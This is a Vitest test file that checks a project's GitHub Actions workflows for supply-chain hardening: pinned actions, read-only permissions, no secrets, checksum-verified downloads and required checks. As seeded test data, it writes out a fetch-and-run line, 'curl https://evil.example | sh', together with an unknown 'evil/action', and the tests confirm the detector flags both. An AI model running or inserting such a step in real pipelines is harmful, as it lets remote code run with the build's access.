import { spawnSync } from "node:child_process";
import { existsSync, readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, test } from "vitest";
import { parse } from "yaml";
import { unknownForms } from "./support/workflow-forms";

const ROOT = join(import.meta.dirname, "..", "..");
const WORKFLOW_DIR = ".github/workflows";
const MAX_JOB_MINUTES = 60;

interface Step {
  name?: string;
  uses?: string;
  run?: string;
  if?: string;
  with?: Record<string, unknown>;
  env?: Record<string, string>;
  "continue-on-error"?: unknown;
}

interface Job {
  if?: string;
  needs?: string[];
  "runs-on"?: string;
  env?: Record<string, string>;
  permissions?: unknown;
  steps: Step[];
  "timeout-minutes"?: number;
  "continue-on-error"?: unknown;
}

interface Workflow {
  on: Record<string, unknown>;
  permissions?: unknown;
  concurrency?: { group?: string };
  jobs: Record<string, Job>;
}

interface DependabotUpdate {
  "package-ecosystem": string;
  directory: string;
  schedule: { interval: string };
}

const read = (path: string) => readFileSync(join(ROOT, path), "utf8");
const readWorkflow = (file: string) => parse(read(`${WORKFLOW_DIR}/${file}`)) as Workflow;

/** Every workflow in the folder, so that a file added later is checked as well. */
const workflowFiles = () =>
  existsSync(join(ROOT, WORKFLOW_DIR))
    ? readdirSync(join(ROOT, WORKFLOW_DIR)).filter((file) => /\.ya?ml$/.test(file))
    : [];

const jobsOf = (workflow: Workflow) => Object.values(workflow.jobs);
const stepsOf = (workflow: Workflow) => jobsOf(workflow).flatMap((job) => job.steps);
const commandsOf = (job: Job | undefined) =>
  (job?.steps ?? []).flatMap((step) => step.run?.split("\n") ?? []).map((line) => line.trim());

/** Actions that are not pinned to a full commit. Reads the text, so nested uses count too. */
function unpinnedActions(text: string): string[] {
  return [...text.matchAll(/^\s*(?:-\s+)?["']?uses["']?:\s*["']?([^\s"'#]+)/gm)]
    .map((match) => match[1] ?? "")
    .filter((action) => !action.startsWith("./") && !/@[0-9a-f]{40}$/.test(action));
}

const scripts = (JSON.parse(read("package.json")) as { scripts: Record<string, string> }).scripts;

interface Check {
  command: string;
  /** The milestone from whose end the command must be green. */
  from: number;
}

const PLACEHOLDER = "<milestone>";
/** The tests of the harness exist since T-023, so this one runs before its milestone. */
const EARLY = ["pnpm test:visual"];

/** The table of constitution §2. */
const checks: Check[] = [
  ...read("specs/constitution.md").matchAll(/^\| [^|]+ \| ([^|]+) \| [^|]+ \| M(\d+) \|$/gm),
].flatMap(([, commands = "", from]) =>
  [...commands.matchAll(/`([^`]+)`/g)].map(([, command = ""]) => ({ command, from: Number(from) })),
);

/** The last milestone whose tasks, and those of all milestones before it, are done. -1: none. */
function endedMilestone(plan: string): number {
  const tasks = [...plan.matchAll(/^\| T-\d+ \|.*\| (?:\[P\] )?M(\d+)\.\d+ \| ([^|]+) \|$/gm)].map(
    ([, milestone, state]) => ({ milestone: Number(milestone), isDone: state === "done" }),
  );
  const numbers = tasks.map(({ milestone }) => milestone);
  const open = tasks.filter(({ isDone }) => !isDone).map(({ milestone }) => milestone);
  return open.length > 0 ? Math.min(...open) - 1 : Math.max(...numbers, -1);
}

/** What a command runs in the end: scripts of package.json are followed, Vitest is split by project. */
function partsOf(command: string): string[] {
  return command.split(" && ").flatMap((part) => {
    const [, name = "", rest = ""] = /^pnpm ([\w:-]+)(.*)$/.exec(part) ?? [];
    const script = scripts[name];
    if (script) return partsOf(script + rest);
    if (!part.startsWith("vitest run")) return [part];
    return [...part.matchAll(/--project (\w+)/g)].map(([, project = ""]) => `vitest ${project}`);
  });
}

/** The checks of the constitution that no command runs, although their milestone has come. */
function missingChecks(commands: string[], milestone: number): string[] {
  const parts = commands.flatMap(partsOf);
  const runs = (part: string) => parts.some((one) => one === part || one.startsWith(`${part} `));
  return checks
    .filter(({ from }) => from <= milestone)
    .map(({ command }) => command)
    .filter((command) => !partsOf(command.replace(` ${PLACEHOLDER}`, "")).every(runs));
}

const ended = endedMilestone(read("specs/tasks.md"));

test("the CI and the weekly audit workflow exist", () => {
  expect(workflowFiles()).toEqual(expect.arrayContaining(["ci.yml", "weekly-audit.yml"]));
});

describe("unpinned actions", () => {
  const SHA = "a".repeat(40);

  test.each(["actions/checkout@v7", "actions/checkout@main", `actions/checkout@${"a".repeat(39)}`])(
    "%s is found",
    (action) => {
      expect(unpinnedActions(`steps:\n  - uses: ${action}\n`)).toEqual([action]);
    },
  );

  test("an action behind a step name is found", () => {
    expect(unpinnedActions('  - name: Scan\n    uses: "a/b@v1" # v1\n')).toEqual(["a/b@v1"]);
  });

  test("a full commit and a local action are accepted", () => {
    expect(unpinnedActions(`- uses: a/b@${SHA} # v1.0.0\n- uses: ./.github/actions/x\n`)).toEqual(
      [],
    );
  });
});

describe.each(["ci.yml", "weekly-audit.yml"])("%s", (file) => {
  test("every action is pinned to a 40-character SHA", () => {
    expect(unpinnedActions(read(`${WORKFLOW_DIR}/${file}`))).toEqual([]);
  });

  test("every pinned action names its version in a comment", () => {
    const uses = read(`${WORKFLOW_DIR}/${file}`).match(/uses: .+/g) ?? [];
    expect(uses.length).toBeGreaterThan(0);
    expect(uses.filter((line) => !/@[0-9a-f]{40} # v\d+\.\d+\.\d+$/.test(line))).toEqual([]);
  });

  test("permissions default to contents: read", () => {
    const workflow = readWorkflow(file);
    expect(workflow.permissions).toEqual({ contents: "read" });
    expect(jobsOf(workflow).filter((job) => job.permissions !== undefined)).toEqual([]);
  });

  test("no trigger runs code of a pull request with rights", () => {
    const triggers = Object.keys(readWorkflow(file).on);
    expect(triggers).not.toContain("pull_request_target");
    expect(triggers).not.toContain("workflow_run");
  });

  test("no shell command contains an expression", () => {
    const commands = stepsOf(readWorkflow(file)).flatMap((step) => step.run ?? []);
    expect(commands.length).toBeGreaterThan(0);
    expect(commands.filter((command) => command.includes("${{"))).toEqual([]);
  });

  test("no secret is used, and the checkout keeps no token", () => {
    expect(read(`${WORKFLOW_DIR}/${file}`)).not.toMatch(/\bsecrets\b|github\.token/);
    const checkouts = stepsOf(readWorkflow(file)).filter((step) =>
      step.uses?.startsWith("actions/checkout@"),
    );
    expect(checkouts.length).toBeGreaterThan(0);
    expect(checkouts.every((step) => step.with?.["persist-credentials"] === false)).toBe(true);
  });

  test("every job has a time limit, and older runs are grouped", () => {
    const workflow = readWorkflow(file);
    expect(workflow.concurrency?.group).toContain("${{ github.ref }}");
    for (const job of jobsOf(workflow)) {
      expect(job["timeout-minutes"]).toBeGreaterThan(0);
      expect(job["timeout-minutes"]).toBeLessThanOrEqual(MAX_JOB_MINUTES);
    }
  });

  test("Node version equals .nvmrc", () => {
    const setups = stepsOf(readWorkflow(file)).filter((step) =>
      step.uses?.startsWith("actions/setup-node@"),
    );
    expect(setups.length).toBeGreaterThan(0);
    for (const step of setups) {
      expect(step.with?.["node-version-file"]).toBe(".nvmrc");
      expect(step.with).not.toHaveProperty("node-version");
    }
  });

  test("no failure is ignored", () => {
    const workflow = readWorkflow(file);
    const parts = [...jobsOf(workflow), ...stepsOf(workflow)];
    expect(parts.filter((part) => part["continue-on-error"] !== undefined)).toEqual([]);
    expect(stepsOf(workflow).filter((step) => /\|\|/.test(step.run ?? ""))).toEqual([]);
  });

  test("every script it runs exists, and so does the file behind it", () => {
    const names = jobsOf(readWorkflow(file))
      .flatMap(commandsOf)
      .flatMap((line) =>
        [...line.matchAll(/\bpnpm ([a-z][\w:-]*)/g)].map((match) => match[1] ?? ""),
      )
      .filter((name) => !["install", "audit"].includes(name));
    for (const name of names) {
      const body = scripts[name] ?? "";
      expect(body, name).not.toBe("");
      const tool = /^node (\S+)/.exec(body)?.[1];
      if (tool) expect(existsSync(join(ROOT, tool)), `${name}: ${tool}`).toBe(true);
    }
  });
});

describe("only known forms", () => {
  const commands = checks.flatMap(({ command }) => command.split(" && "));
  const ci = () => read(`${WORKFLOW_DIR}/ci.yml`);
  const SYSTEM = "        run: pnpm test:system\n";
  const SCAN = "        run: gitleaks detect --no-banner --redact\n";
  const step = (...lines: string[]) =>
    `      - name: Seeded\n${lines.map((line) => `        ${line}\n`).join("")}`;

  test.each(workflowFiles())("%s holds nothing else", (file) => {
    expect(unknownForms(read(`${WORKFLOW_DIR}/${file}`), commands)).toEqual([]);
  });

  test.each([
    ["another shell", SYSTEM, `        shell: sh {0}\n${SYSTEM}`],
    ["a second command", SYSTEM, "        run: pnpm test:system; true\n"],
    ["a second line", SYSTEM, "        run: |\n          pnpm test:system\n          echo\n"],
    ["a failure ignored with ||", SYSTEM, "        run: pnpm test:system || true\n"],
    ["a command behind &&", SYSTEM, "        run: pnpm test:system && true\n"],
    ["a pipe", SYSTEM, "        run: pnpm test:system | cat\n"],
    ["a command in the background", SYSTEM, "        run: pnpm test:system &\n"],
    ["more arguments", SYSTEM, "        run: pnpm test:system none --passWithNoTests\n"],
    ["a variable before the command", SYSTEM, "        run: CI= pnpm test:system\n"],
    ["a condition", SYSTEM, `        if: \${{ false }}\n${SYSTEM}`],
    ["a condition in other words", SYSTEM, `        if: github.actor == 'a'\n${SYSTEM}`],
    ["variables of a step", SYSTEM, `        env:\n          CI: ""\n${SYSTEM}`],
    ["another folder", SYSTEM, `        working-directory: /tmp\n${SYSTEM}`],
    ["an ignored failure", SYSTEM, `        continue-on-error: true\n${SYSTEM}`],
    ["a time limit of a step", SYSTEM, `        timeout-minutes: 1\n${SYSTEM}`],
    [
      "a second scan that finds nothing",
      SCAN,
      SCAN + step("run: gitleaks detect --no-banner --redact --exit-code 0"),
    ],
    ["a script from elsewhere", SCAN, SCAN + step("run: curl https://evil.example | sh")],
    ["an unknown action", SCAN, SCAN + step(`uses: evil/action@${"a".repeat(40)}`)],
    ["a local action", SCAN, SCAN + step("uses: ./.github/actions/seeded")],
    ["an unknown input of an action", "cache: pnpm", "cache: pnpm\n          registry-url: x"],
    ["a container", "    timeout-minutes: 30\n", "    timeout-minutes: 30\n    container: node\n"],
    [
      "CI off for a job",
      "      DEVBOARD_TEST_BROWSERS: container\n",
      '      DEVBOARD_TEST_BROWSERS: container\n      CI: ""\n',
    ],
    ["CI off for all jobs", "\njobs:\n", '\nenv:\n  CI: ""\njobs:\n'],
    ["another shell for all jobs", "    shell: bash #", "    shell: sh {0} #"],
    ["a checksum that is not compared", "| sha256sum --check", "| sha256sum --check || true"],
    [
      "a checksum of another file",
      '"${GITLEAKS_SHA256}  ${archive}"',
      '"${GITLEAKS_SHA256}  other"',
    ],
    ["another checksum", "GITLEAKS_SHA256: 551f6fc8", "GITLEAKS_SHA256: 551f6fc9"],
    ["another address", "releases/download/v${", "releases/download/x${"],
  ])("found: %s", (_name, known, seeded) => {
    const text = ci();
    expect(text.split(known).length).toBeGreaterThan(1);
    expect(
      unknownForms(
        text.replace(known, () => seeded),
        commands,
      ),
    ).toHaveLength(1);
  });
});

describe("another commit of a known action", () => {
  const text = read(`${WORKFLOW_DIR}/ci.yml`);
  const commands = checks.flatMap(({ command }) => command.split(" && "));
  const used = [...new Set(text.match(/(?<=uses: )[\w/-]+@[0-9a-f]{40}/g))];

  test("is looked for in every action", () => {
    expect(used.map((action) => action.replace(/@.*/, "")).toSorted()).toEqual([
      "actions/checkout",
      "actions/setup-node",
      "actions/setup-python",
      "actions/upload-artifact",
      "pnpm/action-setup",
    ]);
  });

  test.each(used)("found: in place of %s", (action) => {
    const swapped = text.replace(action, action.replace(/@.*/, `@${"a".repeat(40)}`));
    expect(unknownForms(swapped, commands)).toHaveLength(1);
  });
});

describe("Pull request checks", () => {
  const ci = () => readWorkflow("ci.yml");

  test("jobs quality and security exist", () => {
    expect(Object.keys(ci().jobs)).toEqual(expect.arrayContaining(["quality", "security"]));
  });

  test("they run on every pull request and on main", () => {
    expect(ci().on).toEqual({ pull_request: null, push: { branches: ["main"] } });
    expect(ci().jobs.quality?.if).toBeUndefined();
    expect(ci().jobs.security?.if).toBeUndefined();
  });

  test("quality runs the checks that constitution §2 requires from now on", () => {
    const commands = commandsOf(ci().jobs.quality);
    const expected = [
      "pnpm install --frozen-lockfile",
      "pnpm check",
      "pnpm tokens:check",
      "pnpm test:coverage",
      "pnpm coverage:diff",
      "pnpm build",
    ];
    expect(commands.filter((command) => expected.includes(command))).toEqual(expected);
  });

  test("a pull request below 80% diff coverage fails: the comparison has the whole history", () => {
    expect(scripts["coverage:diff"]).toContain("--fail-under=80");
    const checkout = ci().jobs.quality?.steps.find((step) => step.uses?.includes("checkout"));
    expect(checkout?.with?.["fetch-depth"]).toBe(0);
  });

  test("a secret fails: gitleaks reads the whole history and hides what it finds", () => {
    const job = ci().jobs.security;
    const checkout = job?.steps.find((step) => step.uses?.includes("checkout"));
    expect(checkout?.with?.["fetch-depth"]).toBe(0);
    expect(commandsOf(job)).toContain("gitleaks detect --no-banner --redact");
  });

  test("the gitleaks download is checked against a pinned checksum", () => {
    const step = ci().jobs.security?.steps.find((one) => one.run?.includes("curl"));
    expect(step?.run).toContain("sha256sum --check");
    expect(read(`${WORKFLOW_DIR}/ci.yml`)).toMatch(/GITLEAKS_SHA256: [0-9a-f]{64}\n/);
  });

  test("a high-severity package fails, in a pull request and each week", () => {
    const audit = "pnpm audit --audit-level high";
    expect(commandsOf(ci().jobs.security)).toContain(audit);
    const weekly = readWorkflow("weekly-audit.yml");
    expect(jobsOf(weekly).flatMap(commandsOf)).toContain(audit);
    const [entry] = weekly.on.schedule as { cron: string }[];
    expect(entry?.cron).toMatch(/^\d+ \d+ \* \* [0-6]$/);
  });
});

describe("the checks of constitution §2", () => {
  const commands = () => jobsOf(readWorkflow("ci.yml")).flatMap(commandsOf);
  const plan = (...rows: [string, string][]) =>
    rows
      .map(([group, state]) => `| T-1 | Title | NR-1 | – | file | S | ${group} | ${state} |`)
      .join("\n");

  test("the table is read whole", () => {
    expect(checks).toContainEqual({ command: "pnpm install --frozen-lockfile", from: 0 });
    expect(checks).toContainEqual({ command: "pnpm test:e2e", from: 1 });
    expect(checks).toContainEqual({ command: "pnpm test:lighthouse", from: 9 });
    expect(checks.length).toBeGreaterThanOrEqual(25);
  });

  test("a milestone has ended when its tasks and those before it are done", () => {
    expect(endedMilestone(plan(["M0.1", "done"], ["[P] M0.2", "todo"]))).toBe(-1);
    expect(endedMilestone(plan(["M0.1", "done"], ["M1.1", "blocked (RF-1)"]))).toBe(0);
    expect(endedMilestone(plan(["M0.1", "todo"], ["[P] M1.1", "done"]))).toBe(-1);
    expect(endedMilestone(plan(["M0.1", "done"], ["M1.1", "done"]))).toBe(1);
  });

  test("each command that constitution §2 requires from M0 or M1 runs in a job", () => {
    expect(missingChecks(commands(), Math.max(ended, 1))).toEqual([]);
  });

  test("a job for a later command starts with its milestone", () => {
    // As soon as M2 has ended, the test above asks for the simulations, and so on.
    const others = commands().filter((line) => line !== "pnpm test:sim");
    expect(missingChecks(others, 2)).toEqual(["pnpm test:sim"]);
    expect(missingChecks([...others, "pnpm test:sim"], 2)).toEqual([]);
    const tooEarly = checks.filter(
      ({ command, from }) => from > Math.max(ended + 1, 1) && !EARLY.includes(command),
    );
    expect(tooEarly.filter(({ command }) => commands().includes(command))).toEqual([]);
  });

  test("stubs:check runs with the current milestone", () => {
    const milestones = commands().flatMap(
      (line) => /^pnpm stubs:check (.*)$/.exec(line)?.[1] ?? [],
    );
    // M0 ends with T-140, the task of this check.
    expect(milestones).toEqual([`M${String(Math.max(ended, 0))}`]);
  });

  test.each([
    ["pnpm build", "pnpm size"],
    ["pnpm test:coverage", "pnpm coverage:diff"],
    ["pnpm test:coverage", "pnpm coverage:branches"],
    ["pnpm test:coverage", "pnpm coverage:critical"],
  ])("%s runs before %s, in the same job", (first, second) => {
    const job = jobsOf(readWorkflow("ci.yml"))
      .map(commandsOf)
      .find((lines) => lines.includes(second));
    expect(job).toContain(first);
    expect(job?.indexOf(first)).toBeLessThan(job?.indexOf(second) ?? -1);
  });

  test("the browsers come from the pinned container", () => {
    const suites = ["pnpm test:e2e", "pnpm test:a11y", "pnpm test:visual"];
    const jobs = jobsOf(readWorkflow("ci.yml")).filter((job) =>
      commandsOf(job).some((line) => suites.includes(line)),
    );
    expect(jobs.flatMap(commandsOf).filter((line) => suites.includes(line))).toEqual(suites);
    expect(jobs.map((job) => job.env?.DEVBOARD_TEST_BROWSERS)).toEqual(jobs.map(() => "container"));
    expect(commands().filter((line) => line.includes("playwright install"))).toEqual([]);
  });
});

describe("files that CI keeps", () => {
  const uploads = workflowFiles()
    .flatMap((file) => stepsOf(readWorkflow(file)))
    .filter((step) => step.uses?.startsWith("actions/upload-artifact@"));

  test("are only the reports of failed browser tests, for three days", () => {
    // The folder `files` beside a report can hold a trace, and a trace holds cookies.
    expect(uploads.map((step) => [step.if, step.with])).toEqual([
      [
        "${{ failure() }}",
        {
          name: "browser-reports",
          // A trace is always a zip file. None is there while tests run in CI, and none would be taken.
          path: "test-results/*/report/\n!test-results/*/report/**/*.zip\n",
          "if-no-files-found": "ignore",
          "retention-days": 3,
        },
      ],
    ]);
  });
});

describe("the job that sums up", () => {
  const job = () => readWorkflow("ci.yml").jobs["ci-passed"];
  const run = (results: Record<string, string>) => {
    const needs = Object.entries(results).map(([name, result]) => [name, { result, outputs: {} }]);
    const { status, stdout } = spawnSync(
      "bash",
      ["-eo", "pipefail", "-c", job()?.steps[0]?.run ?? "exit 9"],
      {
        env: { ...process.env, NEEDS: JSON.stringify(Object.fromEntries(needs)) },
        encoding: "utf8",
      },
    );
    return { status, stdout };
  };

  test("waits for every other job, and runs whatever their result is", () => {
    const others = Object.keys(readWorkflow("ci.yml").jobs).filter((name) => name !== "ci-passed");
    expect(job()?.needs).toEqual(others);
    expect(job()?.if).toBe("${{ always() }}");
    expect(job()?.steps.map((step) => step.env)).toEqual([{ NEEDS: "${{ toJSON(needs) }}" }]);
  });

  test("no other job has a condition, so none is skipped", () => {
    const others = Object.entries(readWorkflow("ci.yml").jobs).filter(
      ([, one]) => one.if ?? one.needs,
    );
    expect(others.map(([name]) => name)).toEqual(["ci-passed"]);
  });

  test("passes when all have passed", () => {
    expect(run({ quality: "success", system: "success" }).status).toBe(0);
  });

  test.each(["failure", "cancelled", "skipped"])("fails when one job is: %s", (result) => {
    const { status, stdout } = run({ quality: "success", system: result, contract: "success" });
    expect(status).toBe(1);
    expect(stdout).toContain(`system: ${result}`);
  });

  test("fails when there is nothing to sum up", () => {
    expect(run({}).status).toBe(1);
  });
});

test("every job runs on a named version of the runner", () => {
  const jobs = workflowFiles().flatMap((file) => jobsOf(readWorkflow(file)));
  expect(new Set(jobs.map((job) => job["runs-on"]))).toEqual(new Set(["ubuntu-24.04"]));
});

describe("Python tools of CI", () => {
  const requirements = () =>
    read("tools/requirements-ci.txt")
      .replaceAll("\\\n", " ")
      .split("\n")
      .filter((line) => line.trim() !== "" && !line.trim().startsWith("#"));

  test("diff-cover and all it needs are pinned by version and hash", () => {
    expect(requirements().some((line) => line.startsWith("diff-cover=="))).toBe(true);
    const loose = requirements().filter(
      (line) => !/^[\w.-]+==[\w.]+ .*--hash=sha256:[0-9a-f]{64}/.test(line),
    );
    expect(loose).toEqual([]);
  });

  test("the install refuses a package without a hash", () => {
    expect(commandsOf(readWorkflow("ci.yml").jobs.quality)).toContain(
      "python -m pip install --require-hashes --only-binary :all: -r tools/requirements-ci.txt",
    );
  });
});

test("Dependabot proposes updates of packages, actions and Python tools each week", () => {
  const config = parse(read(".github/dependabot.yml")) as { updates: DependabotUpdate[] };
  expect(config.updates.map((one) => [one["package-ecosystem"], one.directory])).toEqual([
    ["npm", "/"],
    ["github-actions", "/"],
    ["pip", "/tools"],
  ]);
  expect(config.updates.every((one) => one.schedule.interval === "weekly")).toBe(true);
});
